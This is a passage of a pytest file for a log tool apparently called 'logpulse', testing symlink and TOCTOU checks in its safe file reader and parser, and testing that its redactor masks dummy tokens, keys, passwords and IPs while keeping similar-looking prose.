            lambda _p: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_size=24, st_dev=1, st_ino=10),
        )
        mp.setattr(
            lp_red.os,
            "fstat",
            lambda _fd: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_size=24, st_dev=1, st_ino=20),
        )
        with pytest.raises(ValueError, match="TOCTOU mismatch"):
            lp_red.read_safe_text_file(sample, max_bytes=64)

        mp.setattr(
            lp_red.os,
            "fstat",
            lambda _fd: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_size=999999, st_dev=1, st_ino=10),
        )
        with pytest.raises(ValueError, match="maximum safe byte limit"):
            lp_red.read_safe_text_file(sample, max_bytes=64)

    # 4. Direct parsers.iter_parse_file enforces symlink, S_ISREG, and (st_dev, st_ino) TOCTOU parity
    with pytest.raises(ValueError, match="Invalid log path"):
        lp_parsers.iter_parse_file(None)  # type: ignore[arg-type]

    with monkeypatch.context() as mp:
        mp.setattr(lp_parsers, "is_symlink_or_reparse", lambda _p: True)
        with pytest.raises(ValueError, match="symlink/reparse"):
            lp_parsers.iter_parse_file(sample)

    with monkeypatch.context() as mp:
        mp.setattr(lp_parsers, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(lp_parsers, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(
            lp_parsers.os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFIFO | 0o600, st_dev=1, st_ino=10),
        )
        with pytest.raises(ValueError, match="non-regular"):
            lp_parsers.iter_parse_file(sample)

        mp.setattr(
            lp_parsers.os,
            "lstat",
            lambda _p: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_dev=1, st_ino=10),
        )
        mp.setattr(
            lp_parsers.os,
            "fstat",
            lambda _fd: SimpleNamespace(st_mode=stat.S_IFREG | 0o644, st_dev=1, st_ino=20),
        )
        with pytest.raises(ValueError, match="TOCTOU mismatch"):
            list(lp_parsers.iter_parse_file(sample))


def test_cycle_472_hyphen_prose_kv_and_basic_apikey_clean() -> None:
    """Verify non-secret=keepme, basic check-up complete, and hyphen-attached secrets in Redactor."""
    import logpulse.redactor as lp_red

    red = lp_red.Redactor()
    sample = (
        "non-secret=keepme non-token=safe non-password=keep "
        "basic check-up complete token pre-flight passed api-key read-only mode "
        'node[foo-Bearer tokNode88] Basic Secret-Auth99 Api-Key ab_cd12 app-token="HyphenTok88" '
        "helper-203.0.113.77-token=secretVal99.cmd secret=RealPass12"
    )
    scrubbed = red.redact(sample)
    snap = dict(red.stats)
    assert red.redact(scrubbed) == scrubbed
    assert red.stats == snap

    for prose in (
        "non-secret=keepme",
        "non-token=safe",
        "non-password=keep",
        "basic check-up complete",
        "token pre-flight passed",
        "api-key read-only mode",
    ):
        assert prose in scrubbed

    for leak in ("tokNode88", "Secret-Auth99", "ab_cd12", "HyphenTok88", "secretVal99", "RealPass12", "203.0.113.77"):
        assert leak not in scrubbed
    assert "node[foo-Bearer [REDACTED-TOKEN]]" in scrubbed
    assert 'app-token="[REDACTED-SECRET]"' in scrubbed
    assert "helper-[REDACTED-IP]-token=[REDACTED-SECRET]" in scrubbed
    assert "secret=[REDACTED-SECRET]" in scrubbed


def test_cycle_492_auth_kv_compound_and_non_auth_preserved() -> None:
    """Verify auth= and app-auth= scrub cleanly while non-auth=keep remains untouched and idempotent."""
    import logpulse.redactor as lp_red

    red = lp_red.Redactor()
    sample = "non-auth=keep non-secret=keepme auth=AuthSecret99 app-auth=HyphenAuth99"
    scrubbed = red.redact(sample)
    assert red.redact(scrubbed) == scrubbed
    assert "non-auth=keep" in scrubbed
    assert "non-secret=keepme" in scrubbed
    assert "AuthSecret99" not in scrubbed
    assert "HyphenAuth99" not in scrubbed
    assert "auth=[REDACTED-SECRET]" in scrubbed
    assert "app-auth=[REDACTED-SECRET]" in scrubbed











